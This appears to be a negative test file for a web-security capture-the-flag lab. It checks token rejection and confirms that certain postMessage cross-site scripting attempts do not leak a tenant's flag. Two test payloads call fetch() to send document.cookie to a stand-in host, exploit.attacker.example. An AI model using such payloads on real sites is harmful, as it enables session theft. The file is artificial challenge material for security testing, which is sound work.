import { assert, type Ctx } from '../../cli/harness.ts';
const deliver = async (c: Awaited<ReturnType<Ctx['enter']>>, page: string, url?: string) => {
  await c.post('/exploit-server', { html: page });
  return c.post('/exploit-server/deliver', url ? { url } : {});
};
const post = (message: string) =>
  '<iframe src="https://app.northwind.example/dashboard" onload=\'this.contentWindow.postMessage(' +
  message +
  ', "*")\'></iframe>';

export default async function negative(ctx: Ctx) {
  const anon = ctx.anon();
  assert((await anon.get('/workbench')).status === 401, 'anonymous request must be rejected');
  assert((await anon.get('/enter')).status === 401, '/enter without token');
  assert(
    (await anon.get('/enter?token=' + ctx.forgeToken('wrong-secret', 'u_x'))).status === 401,
    'forged token',
  );

  const c = await ctx.enter('u_normal');
  const clean = (r: { text: string }, what: string) =>
    assert(
      !r.text.includes(ctx.flag('u_normal')),
      what + ' must not reveal the flag: ' + r.text.slice(0, 600),
    );
  clean(await c.get('/workbench'), 'workbench');
  clean(
    await deliver(
      c,
      post('"<img src=x onerror=fetch(`https://exploit.attacker.example/c?`+document.cookie)>"'),
    ),
    'plain string message',
  );
  clean(
    await deliver(
      c,
      post(
        '{type:"theme",banner:"<script>fetch(`https://exploit.attacker.example/c?`+document.cookie)</script>"}',
      ),
    ),
    'script tag through innerHTML',
  );
  assert(ctx.flag('u_normal') !== ctx.flag('u_other'), 'flags differ per tenant');
}
